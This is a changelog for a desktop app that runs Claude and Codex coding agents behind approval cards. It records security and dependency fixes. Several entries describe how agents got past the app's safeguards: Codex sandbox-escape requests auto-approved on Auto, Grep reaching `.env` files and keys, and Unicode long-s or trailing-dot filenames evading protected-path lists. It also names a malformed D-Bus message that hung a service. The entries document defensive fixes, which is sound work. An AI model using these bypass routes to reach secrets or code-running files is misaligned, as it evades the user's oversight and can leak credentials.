# Changelog

## 1.50.12 - Publishing one platform keeps the updates of the others

`release.json` had one version for everything, so a new version started it over
with the platform being published. Until the others were published too, they
were offered no update, security fixes included.

Each platform now has its own version and date in it, and a publish changes
only its own. The server already reads them (SHVIA-WEB 2.114.154). The preview
before the upload shows the others as preserved.

With `SHVIA_PUBLISH_SEM_MESCLAR=1`, and on a first publish, the `release.json`
left by an earlier build is dropped too, so its platforms are not published as
if they were on the server.

## 1.50.11 - A search by the Claude engine's Grep leaves protected files out, or asks

`Grep` was released at every level, Manual and Plan included, if its folder was
inside the project. It goes into hidden files, and its filter reaches even what
Git ignores, so it could bring a `.env` or a key to the model with no card.

Now a filter that asks for protected files, like `.env*`, waits for the person.
Any other search runs without them, and the model is told.

Claude Code offers `Grep` by default only on Windows. On Linux and macOS the
model searches with `grep` in the shell, and on Auto that still reaches a
protected file that Git does not ignore. The runner's README says so now.

## 1.50.10 - When Codex asks to leave its sandbox, the person decides, also on Auto

Codex asks only to run or write outside its sandbox, with the person's own
permissions. The runner sent those requests as ordinary ones, so on Auto, the
default level, the page approved by itself whatever did not look dangerous in
the text, like an `npm install`. "Always allow" and "trust this project" did
the same. Now each request waits for the person. Full is as it was.

Such a card can be refused from the phone, but approved only on the computer,
like the ones the Claude engine marks the same way.

The card also had a number for an id, and the app keeps only text ones. A
session waiting for the person was shown as working, and its card was not given
back after a reload. The id is text now, and Codex still gets its own number.

A file change did not say which files. The card now lists them, or says that
Codex did not.

## 1.50.9 - A Codex that closes as soon as it opens is reported, instead of ending without a word

When the `codex` app-server was gone before the runner wrote its first line,
the write failed with EPIPE, nothing listened for that, and the runner left
with a stack trace in the log. The page learned only that the engine had ended,
not why. With a `codex` that exits at once it happened 300 times out of 300.
Now all 300 say "o app-server do Codex encerrou sem aviso (código 3)", and so
do the model list and the plan usage. A `codex` that closes its input and stays is ended too, so
nothing waits for its answer.

It also made the CI fail now and then, in "an app-server that dies before
answering `initialize`": 3 of 300 runs on a busy machine.

## 1.50.8 - On Linux the quick window opens centered the first time too

The first time it was opened after the app started, its left edge was on the
middle of the screen: at x 800 of 1600, and not at 540. Hidden and opened again
it went to the right place. GTK only knows a window's frame after showing it
once, so its outer size was 0 x 0 when the place was calculated. The size of the
content, which is right from the start, is now used until then.

`scripts/medir-links.sh` also checks that place in the real app, and fails on
1.50.7. macOS and Windows already know the size before showing the window.

## 1.50.7 - A shvia:// link opens its window on Linux instead of freezing the app

With the app open on Linux, a link that opens a window (`shvia://chat`,
`shvia://configuracoes/<section>`) froze the whole app, and every later start
hung too. It has been so since 1.26.2 at least.

The link arrives on the D-Bus thread. There, restoring the new window's place
held a lock while it asked the main thread for the window's size, and the main
thread waited for that lock to announce the same window. Restoring and showing
a window now always happen on the main thread. A second start that rebuilds
the main window took the same path and is covered too. On macOS and Windows a
clicked link already reaches the app on the main thread.

Quitting while a link arrives could freeze the app as well: the main thread
waited for D-Bus to release the instance's name, and the D-Bus thread waited
for the main one to open the window. A link and a second start are now served
on the main thread. Of 30 exits 30 to 59 ms after the link, 3 froze with the
chat and 20 with the quick window. Now none does.

`scripts/medir-links.sh` opens the real app and sends it every kind of link. In
1.50.6 no window opens and nothing answers afterwards. Now each link opens its
window where it was left, and the second start ends in about 70 ms.

## 1.50.6 - Update zbus to 5.19.3, for an advisory about a deadlock this app could not hit

`cargo deny` fails on any push since RustSec listed RUSTSEC-2026-0752 on
31/12/2026. The deadlock stops a D-Bus service that registers, removes or looks
up objects while it answers a call. On Linux the app offers one service, the
single instance: it registers its only object at start, and its only method
just calls the app back.

Only `zbus` and `zbus_macros` move in the lock. The new version rewrites how a
service keeps its objects, so the single instance was tried again with the real
app: a second launch goes to the open window in 48 ms.

## 1.50.5 - Report command and file outcomes from Claude and Codex

The runners pass the engine's error flag and any known command exit code to Code.
A file change that Codex refused or could not write is reported as an error too.
A command that Codex could not start has no exit code: its -1 is not one.
A Codex approval names the tool call it is about, so that a page can show the
result on the card that was approved. The native replay log keeps the original
event. Using the new fields requires a Web client that reads them. Older pages
keep their existing labels.

## 1.50.4 - Show one provider retry warning per Code turn

Claude and Codex show the first retry warning in each turn. Later attempts
keep running silently. Other warnings and the final error still appear.

## 1.50.3 - Require a confirmed plan limit before pausing Code

Claude must name a rejected plan window. Codex must report the plan limit
reason for the active turn. Billing, missing credits and ambiguous failures
keep the provider's message. An outage can report unavailability. A Claude
error result ends the turn once even when the SDK raises the same error
afterward. A delayed Codex completion cannot close a later turn.

## 1.50.2 - Bound the Changes panel read without taking Git's optional index lock

Refreshing Changes leaves the index available for commands such as `git add`.
Desktop reads up to 256 KiB of status records and shows up to 1,000 files.
It reports partial coverage when either limit cuts the list or a path cannot
be represented. A cut rename cannot appear as two files.

## 1.50.1 - Keep a Run spending cap separate from a subscription limit

Claude reports the final cost, the spending warning and the end of the turn.
This preserves the Run's normal stop reason and leaves queued requests available.
A spending cap carries no plan interruption, even after an earlier rate-limit event.

## 1.50.0 - Show local Code activity within its verified Desktop window

The optional `sessionSummaries()` bridge method returns a timestamp and a status
per live agent. An opaque identifier changes when the process is replaced.
Looking does not attach a page, move its cursor or read the saved conversation.
The response omits paths, project names, pending requests, account identifiers
and engine output.

## 1.49.0 - Tell Code why a local engine interrupted a turn

Claude and Codex now distinguish a plan limit from an internal retry, an unavailable
provider and a spending cap. The runner only includes a reset time when the engine
reported one. No prompt is resubmitted and no additional usage request runs.

## 1.48.0 - Identify the revision behind each local Code review

The Changes panel can distinguish a complete local Git listing from an older shell that
does not report coverage. Local diffs carry full blob identifiers and the checked-out
commit when it is stable across the read. This lets Code recheck comments before sending
a batch, even when a file has moved on since its drawer opened.

## 1.47.19 - What the person approves in a card of the Claude engine happens

- **A yes that did nothing.** Claude Code protects some files by itself: `.git`, `.vscode/`, `.idea/`, `.claude/`, `.mcp.json` and the like. After
  the card was approved it asked once more, found nobody to answer and refused: the person had said yes, and Claude read "which is
  a sensitive file". It was so with SDK 0.3.301 and 0.3.358. The yes to that call is now the answer.
- **A command it refused without a word.** At Auto, `mkdir -p .idea; echo x > .idea/workspace.xml` had no card, and Claude Code refused it.
  Now it shows one, which the page never approves by itself.
- `prova:cartao` measures it in CI with the real runner and SDK. Their stand-in for the API moved from `prova:cd` to
  `scripts/ensaio-do-runner.mjs`, for both.

## 1.47.18 - Apply approval changes to the next action in an open Claude session

- A local Claude runner reads the new level before the next tool call, even during a turn.
  An open approval card still needs a separate answer. Unknown or missing levels select Manual.
- The Desktop advertises `recursos.claudeApproval` and waits for the runner to confirm the level.
  A page must send the change and check that reply. An older Web page leaves the startup level in effect.
  This fix is independent of the Code activity and quota proposals. Codex behavior is unchanged.

## 1.47.17 - Update `zbus` to 5.19.2 and `zvariant` to 5.15.2, for two advisories that let another program hang a second launch on Linux

- **`cargo deny` stops on master since 29/12/2026.** RustSec listed RUSTSEC-2026-0740 (`zbus`) and RUSTSEC-2026-0741
  (`zvariant`), one advisory of the project itself (GHSA-v9rf-3vmw-55xv). Every PR would fail on it, whatever it changes.
  The fixed versions came out the same day. The `ignore` list gained nothing.
- **What it did here, on Linux.** `dbus-daemon` passes on some messages that `zbus` finds invalid, and one of them ended the
  connection to the bus. The app's single-instance service stays on that connection for the app's whole life, and any
  program of the same user can write to it. 1.47.14 closed the same consequence by another road, a flag `zbus` did not
  know. This one is a message whose type holds 34 arrays, two in each structure: `dbus-daemon` counts only the arrays that
  follow each other. Measured with the real app, in a private session on a virtual display:

  | After that one message | 1.47.16 (`zbus` 5.19.1) | 1.47.17 (`zbus` 5.19.2) |
  |---|---|---|
  | The single-instance service | gives no answer | answers |
  | Opening the app again with a `shvia://` link | hangs (stopped after 12 s) | goes to the open window in 50 ms |

  The same message with 32 arrays, within the limit, breaks neither. `zbus` 5.19.2 also bounds the memory a message can
  take, and `zvariant` 5.15.2 returns an error where some conversions panicked.
- **The differences were read.** No new dependency and no build script. The only new `unsafe` code that ships is in one file of
  `zvariant`, `shared_signature.rs`: each container points at its own part of a signature that it also keeps alive, and
  nothing changes that signature afterwards.
- **`field-offset` 0.3.6 to 0.3.8**, the withdrawn crate that 1.47.14 left for later because its replacement was a day old.
  It is under GTK 3, for widget templates, which the app does not define. 0.3.8 closes a use-after-free and drops the
  build script. `cargo deny` has no warning left.
- Only those five crates move in the lock (with `zbus_macros` and `zvariant_utils`). `cargo update` also pointed eight
  dependencies of other crates at older versions of `windows-sys`, `getrandom` and `proc-macro-crate` already in the lock,
  which would have changed the Windows build; those were put back.
- `src-tauri/deny.toml`: the written reason for `zvariant` said "no flaw reported", which stopped being true.
- Measured locally: `cargo test --locked` (553 passed, 4 ignored), `cargo deny` on both Rust locks, `npm run build`, and
  `prova:bump`, `prova:doc`, `prova:dependabot`, `prova:tauri-par`, `prova:runner-version` and `prova:instalador`. macOS and
  Windows run in CI only; `zbus` is not in those builds.

## 1.47.16 - The Claude engine always asks before writing a file that runs code later

- At the Edit and Auto levels, Claude's file tools wrote these with no card. They run without anybody running the project: it is
  enough to open the folder in an editor, enter it, make a commit or start an agent.
- They now show a card at every level: a task of the editor (`.vscode/`, `.idea/`), a commit hook (`.husky/`, `.githooks/`,
  `.pre-commit-config.yaml`, `lefthook.yml`), an agent's configuration (`.mcp.json`, `.claude/` commands, agents, hooks and skills, `.cursor/`,
  `.codex/`, `.gemini/`), `.envrc`, `.gitmodules`, `.gitconfig`, `.ripgreprc` and the start-up files of the shells.
- The name asked for and the file a link leads to both count. Where the project itself lives does not: one inside
  `~/.codex/worktrees/` works as before.
- Names are compared the way a disk that ignores case does, here, for instruction files and for protected paths. On a Mac
  `.mcp.jſon`, with a long s, creates `.mcp.json`; on Windows so does a name with a dot at the end. Both got past the lists.
- A shell command that writes one of these files is still judged as a command. `anna` has the same rule from 0.17.1.

## 1.47.15 - Starting a process no longer makes a free Pentest run look busy, or a program just written look broken

A process the app starts holds a copy of every file the app has open, until it begins to run a few milliseconds later. Two
places did not expect that copy.

- **A free Pentest run looked busy.** Before it takes a saved run back, the app looks at the engine's lock and lets it go at
  once. It let go by closing the file, and the lock lived on in the copy: the next look answered "Outro processo está usando
  esta execução agora", with nobody using the run. The app looks again by itself within about 30 s, so the message would
  have gone away. Letting go now unlocks the file explicitly, which frees it for every copy. Measured on Linux with other
  threads starting processes without pause: 712 of 20,000 looks at a free run found it busy before, none of 40,000 after.
- **A program just written looked broken.** Linux refuses to start a file that is still open for writing (error 26), and the
  copy counts. The app writes the Pentest engine and starts it to check its version, so an install could have ended in "não
  executou (erro 26)". Starting a program now waits for the file to close, for up to a second.
- **How they were found.** The first failed one test on macOS in the CI of 1.47.14 on master, which passed when run again.
  The second failed 4 of 100 runs of the whole test suite on one Linux machine, and none of 140 now.
- Each has one short test that keeps such a copy open on purpose, and fails without its fix.

## 1.47.14 - Close four RustSec advisories and land the dependency updates Dependabot proposed on 28/12/2026: `zbus` 5.19.1, `tao` 0.37.3, `etherparse` 0.21.2, `claude-agent-sdk` 0.3.358 (Opus 5.6 and Sonnet 5.6), `vite` 8.4.6, `uuid` 1.30.0 and `libc` 0.2.192

Dependabot opened four PRs on 28/12/2026 (#328, #329, #330, #331). Their changes land here as one versioned commit, never
as a merge of the PRs (the rule from 1.6.35, `docs/build.md`, "Dependabot"). All four failed in CI, as any PR would have:
`cargo deny` reads the RustSec database at run time, and since 1.47.13 it gained four advisories that master's own lock
files match. An update closes all four; the `ignore` list gained nothing.

- **`zbus` 5.16.0 to 5.19.1 in the app (RUSTSEC-2026-0724, Linux).** A single D-Bus message that `zbus` did not understand
  made it stop reading that connection. The one that matters most here is the single-instance service: it stays open for
  the app's whole life, and any program of the same user can write to it. Measured with the real app in a private session,
  with one message carrying an unknown flag: 1.47.13 stopped answering, and a second launch with a `shvia://` link was
  still waiting after 12 s. This version answered the message, and the second launch handed over in under 0.1 s. 5.19.1,
  of 28/12/2026, is the fix on the 5 series, named by the project's own advisory (GHSA-pw6x-mf6v-82h4). `zbus` 6 has to
  wait: three Tauri plugins still ask for 5. The update brings `zvariant` 5.15.1, `zbus_names` 4.3.5 and one new crate by
  the same author, `zcheapstr`.
- **`tao` 0.37.1 to 0.37.3 in the app (RUSTSEC-2026-0717, Linux).** Asking for the display handle when no X display could be
  opened followed a null pointer and ended the process. It now returns an error.
- **`etherparse` 0.21.2 in the capture sidecar (#331; RUSTSEC-2026-0720 and RUSTSEC-2026-0721).** The flaws are in
  `ArpPacket::read` and `IpDefragBuf`. The sidecar uses neither: it only slices the packets it captured.
- **Two crates withdrawn from crates.io move as well.** `async-executor` 1.14.0, which only `zbus` uses here, could touch
  freed memory when a D-Bus connection closed; 1.14.1 fixes that. `pin-project-lite` goes from 0.2.17 to 0.2.19, which
  refuses more invalid code at compile time. `field-offset` 0.3.6 (under GTK 3) is withdrawn too and stays for now: its
  replacement came out the day before this commit.
- **`@anthropic-ai/claude-agent-sdk` 0.3.358 in the Claude runner (#328).** The lock was rebuilt with
  `npm run runner:sdk-bump -- 0.3.358` and equals #328's except for the runner's own version.
  - **The model list moves.** In the client's own list, `opus` and the default model are now Opus 5.6, and `sonnet` is
    Sonnet 5.6. An account can bring its own list: with the one signed in on the machine that measured this, both SDK
    versions gave the same list, with `opus` and `sonnet` still on 5.5 and the two 5.6 models as separate entries.
  - **With no effort picked, the client asks for `medium` on every current model.** Measured against a local stand-in for
    the API. 0.3.352 already did so for Opus 5.5, Sonnet 5.5, Haiku 5.5 and Fable 5.2, but asked for `high` on the two 5.6
    models, which it did not know yet. A project that already picked a 5.6 model and left the effort alone therefore goes
    from `high` to `medium`. The runner's comment said the default was `high`; it now says what was measured.
  - The rest of its changelog (0.3.353 to 0.3.358) asks nothing of the runner. It passes hooks, so the ten-minute limit on
    background subagents stays as it was. The `SubagentStop` changes reach only the ai-memory capture, which decides
    nothing. `persistSession: false` is used only by `--uso`, which runs no task. The first request offers the model the
    same tools as before.
- **`vite` 8.4.6 at the root (#329)**, with `rolldown` 1.6.0 (and its bindings) and `@oxc-project/types` 0.164.0. The lock
  equals #329's except for the app's version. The stylesheet it builds is identical, and the script differs in one spot:
  the module-preload helper now ignores a preload that fails.
- **`uuid` 1.30.0 and `libc` 0.2.192 in the app (#330).** The new order of random sources in `uuid` does not apply: the app
  enables neither `rng-rand` nor `fast-rng`, so its ids still come from the operating system's generator.
- Measured locally: `npm run build`, `cargo test --locked` (551 passed, 4 ignored), the sidecar's tests (23 passed) and
  clippy, the `cargo check` without sidecars, `npm audit` on both npm locks (none), `prova:politica` (152 passed),
  `prova:bootstrap` (10 passed), `prova:cd` and every other `prova:*` step of `ci.yml` that needs no `pwsh` or `fakeroot`.
  `scripts/medir-navegador-local.sh`, which drives the real app on a virtual display, passed its 67 checks. `cargo deny`
  is clean on both Rust locks from the moment RustSec lists 5.19.1 among the fixed versions of `zbus` (its #3841, opened
  by the author of `zbus`); until then it stops on that one advisory.
  `cargo clippy` on this machine's toolchain (1.96) stops on the same `nonminimal_bool` as in 1.47.12, in a file this
  commit does not touch; with that lint allowed the run is clean. macOS and Windows run in CI only.
- #328, #329, #330 and #331 stay open; Dependabot closes them itself once master no longer needs them.

## 1.47.13 - Update `hono` to 4.13.28 in the Claude runner's lock, for the security fixes Dependabot flagged

Dependabot opened #326 on 23/12/2026. Its change lands here as one versioned commit, never as a merge of the PR (the
rule from 1.6.35, `docs/build.md`, "Dependabot").

- **What moves:** `hono` 4.13.18 to 4.13.28, in `claude-runner/package-lock.json` only. The lock equals #326's apart
  from the runner's own version, and it keeps the eight `claude-agent-sdk` platform packages.
- **The app was not exposed.** The runner has no HTTP server and never imports `hono`. It is installed only because
  `@modelcontextprotocol/sdk`, a peer of `@anthropic-ai/claude-agent-sdk`, depends on it. Loading the agent SDK with a
  module trace on opens no package but the SDK itself, which bundles what it uses.
- **Why update anyway:** `npm audit` on the 1.47.12 lock reports one low advisory (GHSA-fchq-xxfc-3c5m, `hono` below
  4.13.26, in its AWS Lambda adapters), and releases 4.13.27 and 4.13.28 fix others. On the new lock it reports none.
- Measured locally: `npm ci` and `npm audit` in the runner, `prova:politica`, `prova:bootstrap`, `prova:cd` (the real
  runner and SDK against the local stand-in for the API), `prova:runner`, `prova:runner-version`, `prova:bump`,
  `prova:guarda`, `prova:doc`, `prova:dependabot` and the other `prova:*` steps of `ci.yml` that need no `pwsh` or
  `fakeroot`. No Rust or front-end source changes; the Rust checks and the platform builds run in CI.

## 1.47.12 - Land the dependency updates Dependabot proposed on 21/12/2026: `claude-agent-sdk` 0.3.352, `typescript` 7.1.2, `vite` 8.4.4 and `rustls` 0.23.49

Dependabot opened three PRs on 21/12/2026 (#322, #323, #324). Their changes land here as one versioned commit, never as
a merge of the PRs (the rule from 1.6.35, `docs/build.md`, "Dependabot"). All three were cut from master 1.47.11, and no
two touch the same file.

- **`@anthropic-ai/claude-agent-sdk` 0.3.352 in the Claude runner (#322).** The range comes from #322, and the lock is
  regenerated with `npm run runner:sdk-bump -- 0.3.352`, as in 1.47.11. This time #322's lock kept all eight platform
  packages (`win32-arm64` included), and the regenerated lock equals it except for the runner's own version. Its
  changelog (0.3.346 to 0.3.352) against the runner:
  - **The breaking change in 0.3.347 does not reach it.** Read-only or `acceptEdits` Bash commands with `$`, brackets,
    comments, assignments, newlines or non-ASCII letters now go to `canUseTool`, and with no callback they are denied.
    The runner passes no `canUseTool`, but its `PreToolUse` hook answers `allow` or `deny` for every call, so the SDK's
    read-only shortcut is never asked. Measured with a scratch copy of `prova:cd` (the real runner and SDK against the
    local stand-in for the API): `echo "dollar=$PWD"`, `ls [p]* && echo bracket-ok # a comment`, `X=1; echo "assign=$X"`,
    a two-line command and `echo ção-ok` all ran, at the `manual` level (five approved cards) and at `auto` (no card).
  - Its steer (`orientacao.mjs`) sends only `user` messages through `streamInput`, so the refusal of control messages
    there (0.3.346) does not apply. It has no custom `spawnClaudeCodeProcess` (the newline rule in 0.3.347), builds a new
    `options` object for each turn and never changes it after `query()` (0.3.349 copies them), and sends no
    cross-session messages (0.3.349, `CLAUDE_CONFIG_DIR` with `settingSources` lacking `'user'`).
  - Three fixes in 0.3.352 are on paths the runner takes. `--modelos` and `--uso` end the process right after one
    control request, the case that could sign a subscription login out during a token refresh. Every turn opens with
    `resume`, and resumed sessions could lose earlier conversation. `result`, which the runner shows only as the text
    of a failed turn, held only the last text block.
  - The `subscriptionType` change (0.3.352) is in `AccountInfo`. The Usage tab reads `subscription_type` from the usage
    control response, which that change does not touch.
  - The model catalogue (`--modelos`) is unchanged at the top: Opus 5.5, Fable 5.2, Sonnet 5.5, Haiku 5.5.
- **`typescript` 7.1.2 and `vite` 8.4.4 at the root (#323).** The ranges from #323, and a lock npm regenerated that
  equals #323's except for the app's version: `rolldown` 1.5.1 (and its bindings), `@oxc-project/types` 0.163.0,
  `postcss` 8.5.35, `source-map-js` 1.3.0, and the TypeScript platform packages at 7.1.2 (with a new `android-arm64`).
  A plain `npm install` resolved `vite` 8.4.5, published at 08:26 UTC on 21/12, about an hour before this commit. The
  lock pins the 8.4.4 that #323 proposed and its CI ran, and Dependabot proposes 8.4.5 on its next run. `tsc` and
  `vite build` pass with no change to the source.
- **`rustls` 0.23.49 in the app (#324)**, in `src-tauri/Cargo.lock` only: `cargo update -p rustls --precise 0.23.49`
  gives #324's lock exactly, apart from the app's version. Its headline change, a post-quantum and a classical key share
  by default, leaves the app's handshake as it was. The app builds `rustls` with the `ring` provider only (`reqwest` with
  `rustls-no-provider`), whose groups (`secp384r1`, `x25519`, `secp256r1`) hold no post-quantum one, so the new default
  still sends the one classical share 0.23.48 sent. This was read from the crate source, not captured on the wire. The
  capture sidecar has no `rustls`.
- Measured locally: `npm run build`, `cargo test --locked` (551 passed, 4 ignored), `cargo deny check`, the `cargo check`
  without sidecars, `prova:bump`, `prova:guarda`, `prova:doc`, `prova:dependabot`, `prova:tauri-par`, `prova:runner`,
  `prova:runner-version`, `prova:politica` (152 passed), `prova:bootstrap` (10 passed), `prova:cd` and every other
  `prova:*` step of `ci.yml` pass. `cargo clippy` on this machine's toolchain (1.96) stops on one `nonminimal_bool` in
  `src/code_bridge/resume_owner.rs`, which this commit does not touch. CI's 1.100.1 passed the same code on 1.47.11, and
  with that one lint allowed the local run is clean. Not measured here: `prova:instaladores-ps1` and `prova:ps1` (no
  `pwsh`), the package step of `prova:pacman` (no `fakeroot`), the capture sidecar's crate (unchanged), and the Windows
  and macOS jobs. CI runs them.
- #322, #323 and #324 stay open; Dependabot closes them itself once master no longer needs them.

## 1.47.11 - Land the dependency updates Dependabot proposed on 14/12/2026: `serde` 1.0.230, `claude-agent-sdk` 0.3.345 and `vite` 8.4.2

Dependabot opened four PRs on 14/12/2026 (#316, #317, #318, #320). Their changes land here as one versioned commit, never
as a merge of the PRs (the rule from 1.6.35, `docs/build.md`, "Dependabot"). All four were cut from master 1.47.10, and no
two touch the same file.

- **`serde` 1.0.230 in the app (#316) and in the capture sidecar (#320)**, in `src-tauri/Cargo.lock` and
  `src-tauri/traffic-capture/Cargo.lock` only (`serde`, `serde_core`, `serde_derive`).
- **`@anthropic-ai/claude-agent-sdk` 0.3.345 in the Claude runner (#317), with a lockfile regenerated here.** The
  lockfile on #317's branch dropped the `@anthropic-ai/claude-agent-sdk-win32-arm64` entry that 0.3.345 still lists as
  an optional dependency, so `npm ci` refused it ("Missing ... from lock file"), and `install.sh` uses `npm ci`. This
  commit takes the range from #317 and rebuilds the lock with `npm run runner:sdk-bump -- 0.3.345`, which keeps every
  platform package. Its changelog (0.3.337 to 0.3.345) does not reach the runner:
  - The runner keeps `permissionMode: "default"` and decides through its own hook, so the `acceptEdits` change for `mv`
    (0.3.340) and the auto-mode changes (0.3.337, 0.3.339) do not apply.
  - It passes no `sandbox`, no inline `settings` and no `mcpServers`, so the `sandbox` `allowRead` change and the
    `settingsDelivery` deprecation (0.3.345), and the MCP SDK v1 deprecation (0.3.340), do not apply either.
  - Its `streamInput` sends `user` messages only, never the `assistant` or `compact_boundary` messages that 0.3.345
    deprecates.
  - The model catalogue the SDK offers (`--modelos`) is unchanged at the top: Opus 5.5, Fable 5.2, Sonnet 5.5, Haiku 5.5.
- **`vite` 8.4.2 at the root (#318).** The range in `package.json` and the lock, with `rolldown` 1.4.0 (and its bindings),
  `@rolldown/pluginutils` 1.1.2 and `@oxc-project/types` 0.161.0, which it asks for.
- Measured locally: `npm run build`, `prova:bump`, `prova:dependabot`, `prova:tauri-par`, `prova:runner`,
  `prova:runner-version`, `prova:politica` (152 passed) and `prova:cd` (the real runner and SDK against a local stand-in
  for the API) pass. Clippy and the Rust tests run in CI.
- #316, #317, #318 and #320 stay open; Dependabot closes them itself once master no longer needs them.

## 1.47.10 - The anna staging's install hint updates the shvia-code checkout first and says when it is behind the Release

Build script only (`scripts/stage-anna.mjs`); the app is unchanged.

- **What happened.** On samirb3 on 11/12/2026, `./build-local.sh --publish` of 1.47.9 stopped at the anna staging (D5):
  the installed anna was 0.16.8 and the latest shvia-code Release was 0.17.0. The guard was right. Its hint,
  `cd ../shvia-code && ./install.sh`, was not enough: that checkout was 7 commits behind the Release, and `install.sh`
  builds whatever is checked out, so following the hint would have installed 0.16.x again and the next publish would
  have stopped the same way.
- **The hint now names the whole command,** run from this repository's root: `git -C ../shvia-code pull --ff-only &&
  ../shvia-code/install.sh`. It names `../SHVIA-CODE` instead when that is the folder beside this repository. The same
  command is in the three places that say to install: the latest-Release refusal, the floor refusal, and a publish
  that finds no anna.
- **The latest-Release refusal says when the checkout is behind too.** It reads the sibling checkout's `version.md`.
  When that is older than the Release, it says so, since its `install.sh` alone would install an older anna again.
  With no sibling checkout, it says none was found. The checkout is only read, never pulled from here.
- **`--source-check`** (`npm run anna:check`) prints the same advice on a `fix:` line when the anna is older than the
  latest Release. Its other lines and its exit codes are unchanged.
- `docs/build.md` says why the pull comes first.

Checked: `node --check`, the read-only `--source-check` with the installed anna (no change) and with an old one, and a
throwaway copy of the script beside a fake sibling checkout (0.16.8, then 0.17.0, then the `SHVIA-CODE` spelling) and a
fake anna answering 0.16.8. Every refusal exits 1 before anything is copied. Not run: the CI's tests and a full build.

## 1.47.9 - Pin the folder fence's refusal of names that cannot be kept exactly with three Linux tests

Tests and records only; the app behaves as in 1.47.8. 1.47.8 shipped without a test of its own. Its refusal is the kind
of change that breaks without anyone seeing: a folder approximated with `�` is a folder nobody picked, kept in the
fence.

- **`cerca.rs` `tests_cerca`:**
  - `autorizar` refuses a folder named with bytes that are not UTF-8 (`caf\xE9`) with
    `codigo: pasta_nome_nao_representavel`. Every file in the configuration folder keeps its bytes: the list, which
    already holds one folder, and the migration marker. No temporary file is left;
  - a link with a valid name to such a folder is refused the same way.
- **`dialogos.rs` `tests`:** `gravar_no_mapa` (J5) with such a folder leaves `ultimas-pastas.json` with the same bytes
  and mtime.
- **Linux only** (`#[cfg(target_os = "linux")]`):
  - the names are built from raw bytes, which Linux accepts;
  - macOS's APFS refuses them, so on the macOS runner the folder could not be created and the test would fail without
    measuring anything;
  - Windows names are not bytes.
- **Proof by reversion:** with 1.47.7's `persistencia.rs` and `dialogos.rs` the three go red. With 1.47.8's code they
  pass.
- **The F07/D22 record** (`.continue/20261207-f07-folder-grant-persistence.md`):
  - **a correction:** an entry an earlier version stored approximated is not harmless. If a folder with that literal `�`
    name is ever created at that path, the entry authorizes it;
  - **what was run:** what the review of #313 measured before the merge (build, tests, clippy, provas, a harness with
    real non-UTF-8 folders);
  - **the merge:** 1.47.8 landed as `f7530fd`.

## 1.47.8 - «Autorizar esta pasta» refuses a folder whose name cannot be kept exactly, instead of storing and answering an approximation

**Validation pending.** Static review only: no test, build, native dialog or Desktop was run. The scenarios are in
`.continue/20261207-f07-folder-grant-persistence.md`.

F07/D22's open item. A folder name that is not valid text (bytes that are not UTF-8 on Linux, an unpaired surrogate on
Windows) went through `to_string_lossy` in three places, which writes `�` for each bad sequence:
- the real path stored in `pastas-autorizadas.json`;
- the path `pickFolder` answered;
- the parent remembered in `ultimas-pastas.json`.

So the fence kept a path that names another folder, or none, and the page heard a name that was not the one chosen.

- **`cerca/persistencia.rs` `autorizar()` checks the name before the lock.** The folder as picked, and its real path
  after `canonicalize` (a link with a valid name can lead to one that is not), must both be valid text.
  - If either is not, it returns the new `Falha` `NomeNaoRepresentavel`, with `codigo: pasta_nome_nao_representavel`
    and a sentence with no path.
  - The check runs before anything is read or written: the authorized list and the migration marker
    (`pastas-autorizadas.migrada`) stay as they were.
  - An accepted folder is stored with its exact text.
- **`pickFolder` answers through its existing contract.**
  - A refusal is `ok: false` with `{error, codigo}`, like the other failures since 1.46.16.
  - Success answers the exact picked path.
  - A cancel is unchanged: `{path: null, canceled: true}`, nothing touched.
- **The J5 last-folder preference never stores an approximation.** `gravar_no_mapa` skips a path that is not valid
  text before it takes its lock or reads the file, so `ultimas-pastas.json` and the previous preference stay as they
  were.
  - This applies to every purpose ('pasta', 'arquivos', 'salvar').
  - A picked folder whose own name is the bad one still has its parent remembered, when the parent's path is valid
    text.
- **A name that contains `�` as real text is exact text,** and works as before.
- **Docs:**
  - ADR-031's list of `pickFolder` codes and the shim's comment name the new code;
  - the D22 record gains the request, the answer and five batch scenarios.

## 1.47.7 - The shvia:// link line tells a real App Translocation from a folder of the person's named AppTranslocation

**Validation pending.** Static review only: no test, build, Desktop or link was run or opened. The scenarios are in
`.continue/20261205-j5-macos-link-handler.md`.

The macOS Diagnostics line «Destino dos links shvia://» (1.46.9) took any path containing `/AppTranslocation/` as a copy
macOS was running through App Translocation. Two checks in `src-tauri/src/diagnostico/links.rs` did that:
- **the location of the target** (`onde`);
- **the check of the running copy** (`item`).

So with `~/Projetos/AppTranslocation/ShvIA.app`, an ordinary folder of the person's:
- **opened from there,** the copy was never compared with what macOS would pick, and the line said «não foi possível
  determinar: esta cópia roda num local temporário do macOS» even when macOS pointed to that very copy;
- **another ShvIA there** was described as «num local temporário do macOS» instead of «numa pasta do usuário».

**Now both checks use one test, `translocada()`.** A path counts as translocated only inside macOS's per-user temporary
area, where Gatekeeper mounts a translocated app (`/private/var/folders/…`, or `/var/folders/…` when the path could not
be resolved). It must also have a whole path component named `AppTranslocation`. With that folder:
- **macOS pointing to the copy that runs:** «esta instalação (versão X)».
- **another copy there:** «outra instalação do ShvIA (versão Y, numa pasta do usuário)».
- **a real translocation** keeps its warning and its hint to move the app to Aplicativos.

**Unchanged:**
- the development build line;
- the read-only query to macOS (`URLForApplicationToOpenURL:`, nothing is opened);
- the default application;
- the locations by kind, so the panel and the copied report still carry no personal path;
- the other platforms.

**Docs:** the J5 record gains the request, the answer and the batch scenarios.

## 1.47.6 - docs/build.md says how to investigate a checkout lock refusal at step 4/4 of the Windows build

Documentation only, and the investigation is a hypothesis for the test batch. 1.46.31 made `build-local.ps1` take the
checkout lock. Its D9 generation (`release-manifest.mjs`) works under that lock only if `heldByParent` holds: the same
run id (`SHVIA_MANIFEST_RUN_ID`), the generator's parent pid equal to the PowerShell `$PID` that owns the lock, and the
same host. The P1 record left one case open: a `node` that starts the real `node.exe` through an intermediate process.
The generator's parent is then the intermediate, and the build is refused by its own lock at step 4/4. CI's Windows
installer job covers the normal run (`setup-node`'s `node.exe`, started directly).

- **`docs/build.md`,** after "Since 1.46.31 `build-local.ps1` takes the lock too":
  - how to tell that a step 4/4 refusal names this same build (the holder's pid is `$PID`, its run id
    `build-local-ps1-<pid>-…`);
  - the three conditions of `heldByParent`, and which part of the message points at each;
  - what `Get-Command node -All` shows (aliases and functions, `.cmd`, `.ps1`, the `.exe`'s folder), and what it
    cannot (a launcher `.exe` looks like Node);
  - the process evidence still needed, collected without running the build or touching the lock: `$PID` against
    `node -p "process.ppid"` and `process.execPath`, and the intermediate's `Win32_Process` row;
  - **keep the lock:**
    - no removal while a build runs;
